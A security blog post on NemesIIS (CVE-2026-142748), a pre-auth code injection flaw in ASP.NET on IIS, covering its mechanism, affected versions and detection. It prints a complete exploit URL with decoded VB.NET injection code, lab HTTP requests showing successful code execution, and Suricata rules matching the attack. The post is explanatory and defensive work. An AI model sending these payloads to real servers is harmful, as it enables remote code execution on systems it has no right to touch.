---
title: "A tale of two paths: NemesIIS (CVE-2026-142748)"
description: "Understanding and detecting NemesIIS, a critical remote code execution vulnerability in ASP.NET on IIS."
date: 2026-12-11
tags:
  - vulnpocalypse
  - ASP.NET
  - IIS
  - Windows
---

## Intro

On December 8th, details began emerging about NemesIIS (CVE-2026-142748), a pre auth RCE in ASP.NET on IIS with a CVSS 3.1 score of **9.8**.<sup><a href="#ref-1" aria-label="Reference 1">[1]</a></sup>

A few things make this vuln particularly bad:

- It’s remotely exploitable without credentials.
- It affects the default IIS + ASP.NET configuration.
- A single HTTP request can trigger code execution.
- Exploit details and a public PoC appeared shortly after the patch, giving defenders little time to react.

There’s been a lot of hype over the last few months around vulns that didn’t quite have the impact people expected (ahem, php2shell, \*2shell), but this isn’t one we should sleep on. If you or your organization runs an affected IIS server, apply the .NET Framework security update as soon as possible.<sup><a href="#ref-22" aria-label="Reference 22">[22]</a></sup>

In this post, I’ll walk through why the vuln exists, how exploitation works, and what defenders can do to mitigate and detect it.
 
## How IIS handles an HTTP request

Before we begin, let’s quickly explain some core concepts:

- **HTTP.sys** is the Windows kernel driver that listens for HTTP/S requests on behalf of IIS. It parses each incoming request and queues it for an IIS worker process to handle.
- **IIS** (Internet Information Services) is Microsoft’s web server for Windows.
- **ASP.NET** is Microsoft’s web framework. It routes incoming HTTP requests to the web app’s server side code, which developers can write in .NET languages like C# or VB.NET.

A typical HTTP request for an ASP.NET page follows a path something like this:

HTTP request → HTTP.sys → IIS → ASP.NET → application code (C# or VB.NET)

## How ASP.NET compiles a page

When an .aspx page is requested for the first time, ASP.NET dynamically compiles it into a .NET assembly. To do this, ASP.NET first generates source code from the .aspx page, typically in C# or VB.NET. The resulting assembly is then loaded and executed within the IIS process (`w3wp.exe`) to generate the HTTP response.

Because the generated source code has different line numbers and structure from the original .aspx file, ASP.NET uses compiler directives to map sections of the generated code back to their corresponding source files and line numbers. In VB.NET, this is done using the `#ExternalSource` directive.

For example, the directive below maps the generated code that follows it back to line 1 of `app.aspx`:

```vb frame="none" showLineNumbers=false
#ExternalSource("C:\inetpub\wwwroot\app.aspx", 1)
```

## Code injection in ASP.NET

At its core, NemesIIS is a code injection vulnerability in ASP.NET’s dynamic compilation process. ASP.NET doesn’t properly escape the (user controllable) filename parameter when writing it into `#ExternalSource` directives, and as a result, the VB.NET compiler can interpret specially crafted input as executable source code.

Exploiting this vulnerability over HTTP presents an interesting challenge, however: triggering dynamic compilation requires requesting a legitimate, compilable .aspx page, while injecting code requires the request path to also contain the VB.NET payload. As it turns out, IIS, ASP.NET, and Windows don’t all parse and normalize request paths the same way.

By exploiting these differences, an attacker can construct a request path that Windows resolves to a legitimate .aspx file, while ASP.NET retains the original request path, including the injected VB.NET code, for use during compilation. This effectively allows the attacker to satisfy the requirements for loading a valid ASP.NET page while simultaneously influencing the source code generated during compilation.

When ASP.NET compiles and initializes the resulting page, the injected VB.NET code executes within the IIS worker process. 

If you’re interested in digging a little deeper, I’d recommend checking out VulnCheck’s analysis<sup><a href="#ref-13" aria-label="Reference 13">[13]</a></sup> and Searchlight Cyber’s original write up.<sup><a href="#ref-6" aria-label="Reference 6">[6]</a></sup>

## Exploiting NemesIIS

Let’s take a look at an example URL based on Searchlight Cyber’s original PoC. The individual components of the URL are color coded and explained below.

<figure>
<pre style="white-space:pre-wrap;overflow-wrap:anywhere;background:light-dark(#eeeeee,#202020);color:light-dark(#242424,#dddddd)"><code>http://10.37.129.3<span style="color:light-dark(#07579a,#79b8ff)">/(X(A))/</span>:<span style="color:light-dark(#914313,#ffb478)">%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Headers(%E2%80%9CX-Marker%E2%80%9D)=%E2%80%9Chackedhacked%E2%80%9D%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8&#x27;</span><span style="color:light-dark(#a32c45,#f97583)">/.../.../.../.../.../.../.../.../</span><span style="color:light-dark(#286438,#85e89d)">Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx</span><span style="color:light-dark(#703e98,#d2a2ee)">/ssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x</span></code></pre>
</figure>

- <strong style="color:light-dark(#07579a,#79b8ff)">Cookieless session token</strong> — Triggers ASP.NET’s cookieless session handling and URL rewriting.
- <strong style="color:light-dark(#914313,#ffb478)">Encoded VB.NET</strong> — Contains the injected VB.NET code and syntax used to escape the filename parameter.
- <strong style="color:light-dark(#a32c45,#f97583)">Traversal sequence</strong> — Manipulates filesystem path resolution to reach the target ASP.NET page outside the application’s web root.
- <strong style="color:light-dark(#286438,#85e89d)">WinSxS file path</strong> — Identifies an existing, compilable .aspx page.
- <strong style="color:light-dark(#703e98,#d2a2ee)">Trailing path and query</strong> — Lengthens the path and triggers a path parsing discrepancy.

Here’s the URL decoded VB.NET code:

```vb frame="none"
:”,1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Headers(“X-Marker”)=“hackedhacked”
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'
```

So what does this look like in practice? Below are a couple of HTTP requests and responses I captured while testing NemesIIS in a lab environment.

**Lab environment**

- Windows Server 2025 Standard Evaluation (24H2, build 26100.34034)
- IIS 10.0
- .NET Framework 4.8.1 (release 533509)
- ASP.NET (`System.Web.dll` build 4.8.9366.0 after updates)

**Successful exploitation attempt**

```http
GET /(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Write(%E2%80%9CNEMESIIS-R%E2%80%9D)%E2%80%A8r.Write(%E2%80%9CCE:%E2%80%9D)%E2%80%A8r.Write(System.Environment.MachineName)%E2%80%A8r.Headers(%E2%80%9CX-NemesIIS%E2%80%9D)=%E2%80%9C4ab7bea0%E2%80%9D%E2%80%A8r.Flush%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x HTTP/1.1
Host: 192.168.56.240
User-Agent: nemesiis-cve-2026-142748-poc
Accept: */*
Connection: close


HTTP/1.1 200 OK
Cache-Control: private
Transfer-Encoding: chunked
Content-Type: text/html; charset=utf-8
Server: Microsoft-IIS/10.0
X-NemesIIS: 4ab7bea0
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Fri, 11 Dec 2026 02:51:54 GMT
Connection: close

NEMESIIS-RCE:WIN-S3393MUJHEC
```

**Unsuccessful exploitation attempt**

I repeated the test after installing the December 8th .NET Framework security update (KB5137282).

```http
GET /(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Write(%E2%80%9CNEMESIIS-R%E2%80%9D)%E2%80%A8r.Write(%E2%80%9CCE:%E2%80%9D)%E2%80%A8r.Write(System.Environment.MachineName)%E2%80%A8r.Headers(%E2%80%9CX-NemesIIS%E2%80%9D)=%E2%80%9C66a40c29%E2%80%9D%E2%80%A8r.Flush%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x HTTP/1.1
Host: 192.168.56.240
User-Agent: nemesiis-cve-2026-142748-poc
Accept: */*
Connection: close


HTTP/1.1 400 Bad Request
Content-Type: text/html
Server: Microsoft-IIS/10.0
X-Powered-By: ASP.NET
Date: Fri, 11 Dec 2026 03:21:26 GMT
Connection: close
Content-Length: 11

Bad Request
```

Keep in mind that an HTTP status code alone isn’t necessarily a reliable indicator of successful exploitation.

## Affected and fixed versions

| Product | Affected versions | Fixed versions |
| --- | --- | --- |
| Microsoft .NET Framework 3.5 | from 3.5.0 before 2.0.50727.9192 | 2.0.50727.9192 and later |
| Microsoft .NET Framework 3.5 AND 4.6.2/4.7/4.7.1/4.7.2 | from 3.0.0.0 before 2.0.50727.8990 AND 4.7.4152.0 | 2.0.50727.8990 and 4.7.4152.0 and later |
| Microsoft .NET Framework 3.5 AND 4.7.2 | from 4.7.0 before 2.0.50727.9077 AND 4.7.4152.0 | 2.0.50727.9077 and 4.7.4152.0 and later |
| Microsoft .NET Framework 3.5 AND 4.8 | from 4.8.0 before 2.0.50727.9077 AND 4.8.4813.0 | 2.0.50727.9077 and 4.8.4813.0 and later |
| Microsoft .NET Framework 3.5 AND 4.8.1 | from 4.8.1 before 2.0.50727.9192 AND 4.8.9366.0 | 2.0.50727.9192 and 4.8.9366.0 and later |
| Microsoft .NET Framework 4.8 | from 4.8.0 before 4.8.4813.0 | 4.8.4813.0 and later |
| Microsoft .NET Framework 4.8.1 | from 4.8.0.0 before 4.8.9366.0 | 4.8.9366.0 and later |

For the KB that applies to your server, match your Windows release and .NET Framework version in Microsoft’s security advisory.<sup><a href="#ref-1" aria-label="Reference 1">[1]</a></sup><sup><a href="#ref-29" aria-label="Reference 29">[29]</a></sup>

## Detecting NemesIIS

There are a couple of ways we can go about detecting NemesIIS exploitation. From a network perspective, we can look for characteristics of exploitation attempts in HTTP requests. On the host, we can look for unusual activity associated with the IIS worker process (`w3wp.exe`).

Ideally, we’d have visibility into both. Network traffic can help us identify exploitation attempts, while endpoint telemetry can help us determine what actually happened on the server.

**Network based detection**

VulnCheck has published two Suricata rules for detecting NemesIIS exploitation attempts.<sup><a href="#ref-13" aria-label="Reference 13">[13]</a></sup>

The first rule looks for URL encoded Unicode characters associated with the code injection vulnerability.

```
alert http any any -> any any ( \
    msg:"VULNCHECK CVE-2026-142748 Microsoft .NET Framework ASP.NET Request Path Code Injection Attempt"; \
    flow:to_server,established; \
    http.uri.raw; content:"%E2%80%A"; nocase; \
    pcre:"/^[^?]*(?:%E2%80%9[CD]|%EF%BC%82)[^?]*%E2%80%A[89]/i"; \
    reference:cve,CVE-2026-142748; \
    classtype:web-application-attack; \
    sid:12705019; rev:1; \
    metadata: deployment Datacenter, deployment SSLDecrypt; \
)
```

The second rule looks for characteristics of path traversal attempts associated with NemesIIS.

```
alert http any any -> any any ( \
    msg:"VULNCHECK CVE-2026-142748 Microsoft .NET Framework ASP.NET Canonicalization Bypass (Long Path Variant) Attempt"; \
    flow:to_server,established; \
    http.uri; content:".."; \
    http.uri.raw; content:"/"; \
    pcre:"/^[^?]{150}/"; \
    pcre:"/^[^?]*(?:[\/\\]|%2f|%5c)(?:\.|%2e){2}(?:\.|%2e|%20)+(?:[\/\\]|%2f|%5c)/i"; \
    reference:cve,CVE-2026-142748; \
    classtype:web-application-attack; \
    sid:12705018; rev:1; \
    metadata: deployment Datacenter, deployment SSLDecrypt; \
)
```

**Host based detection**

There are a few things worth looking for on the host when investigating potential NemesIIS exploitation.

- **ASP.NET compilation activity** — Unexpected compilation events associated with the IIS worker process.
- **Process creation** — Unusual child processes spawned by `w3wp.exe`.
- **File activity** — Unexpected files created or modified by the IIS worker process.

Keep in mind that ASP.NET can compile pages and write files as part of normal operation. It helps to know what’s typical for the application you’re investigating.

4ndr3w6 has published a collection of Sigma rules covering several of these behaviors.<sup><a href="#ref-18" aria-label="Reference 18">[18]</a></sup>

Huntress covers endpoint detection in detail.<sup><a href="#ref-7" aria-label="Reference 7">[7]</a></sup> 

For examples of post compromise activity, see eSentire’s incident write up.<sup><a href="#ref-20" aria-label="Reference 20">[20]</a></sup>

## References

<span id="ref-1">[1]</span> <https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748>

<span id="ref-2">[2]</span> <https://techcommunity.microsoft.com/blog/azurenetworksecurityblog/addressing-cve-2026-142748-upgrade-guidance-and-azure-waf-mitigations/4580359>

<span id="ref-3">[3]</span> <https://www.cisa.gov/news-events/alerts/2026/12/10/critical-vulnerabilities-impacting-aspnet-and-net-framework-require-immediate-patching>

<span id="ref-4">[4]</span> <https://cert.europa.eu/publications/security-advisories/2026-024/>

<span id="ref-5">[5]</span> <https://www.cve.org/CVERecord?id=CVE-2026-142748>

<span id="ref-6">[6]</span> <https://www.slcyber.io/research/nemesiis-writeup>

<span id="ref-7">[7]</span> <https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet>

<span id="ref-8">[8]</span> <https://www.aikido.dev/blog/nemesiis>

<span id="ref-9">[9]</span> <https://nemesiis.org/>

<span id="ref-10">[10]</span> <https://watchtowr.com/intelligence/nemesiis-microsoft-iis-remote-code-execution-cve-2026-142748/>

<span id="ref-11">[11]</span> <https://viz.greynoise.io/articles/9a21fe84-83f8-4a15-a4b1-30baa011bce6>

<span id="ref-12">[12]</span> <https://binarydefense.com/resources/blog/nemesiis-cve-2026-142748-remote-code-execution-in-classic-asp-net-on-iis>

<span id="ref-13">[13]</span> <https://www.vulncheck.com/blog/cve-2026-142748-nemesiis>

<span id="ref-14">[14]</span> <https://github.com/BLuef0x27/nemesiis-detection-kit>

<span id="ref-15">[15]</span> <https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2026/CVE-2026-142748.yaml>

<span id="ref-16">[16]</span> <https://github.com/dinosn/CVE-2026-142748>

<span id="ref-17">[17]</span> <https://gist.github.com/HackingLZ/c69ef60397bf9ab1d79bbb23a0dbd780>

<span id="ref-18">[18]</span> <https://gist.github.com/4ndr3w6/f145c029cba3dadc64c6caeb9c4357f1>

<span id="ref-19">[19]</span> <https://gist.github.com/4ndr3w6/d9fbb54f63a38c32ba7817ac47c531b8>

<span id="ref-20">[20]</span> <https://www.esentire.com/blog/iis-it-over-yet-tracking-nemesiis-exploitation-and-post-compromise-activity>

<span id="ref-21">[21]</span> <https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/>

<span id="ref-22">[22]</span> <https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/>

<span id="ref-23">[23]</span> <https://www.tenable.com/blog/cve-2026-142748-nemesiis-faq-remote-code-execution-in-microsoft-iis-asp-net-framework#is-patching-enough>

<span id="ref-24">[24]</span> <https://www.elastic.co/security-labs/threat-command/nemesiis-iis2bleed-detection>

<span id="ref-25">[25]</span> <https://www.elastic.co/security-labs/threat-command/nemesiis-post-exploitation-hunting-iis>

<span id="ref-26">[26]</span> <https://www.rapid7.com/blog/post/ra-exploit-agnostic-webshell-detections-how-rapid7-caught-nemesiis-cve-2026-142748-on-day-zero/>

<span id="ref-27">[27]</span> <https://www.crowdstrike.com/en-us/blog/crowdstrike-responds-to-exploitation-nemesiis/>

<span id="ref-28">[28]</span> <https://www.sophos.com/en-gb/blog/nemesiis-exploitation-targets-asp-net-machine-keys>

<span id="ref-29">[29]</span> <https://learn.microsoft.com/en-us/dotnet/framework/release-notes/2026/12-08-december-cumulative-update>

<span id="ref-30">[30]</span> <https://www.ncsc.gov.uk/news/active-exploitation-of-vulnerability-affecting-microsoft-net-framework-aspnet>

<span id="ref-31">[31]</span> <https://www.cyber.gov.au/alert/critical-vulnerability-in-microsoft-net-framework>
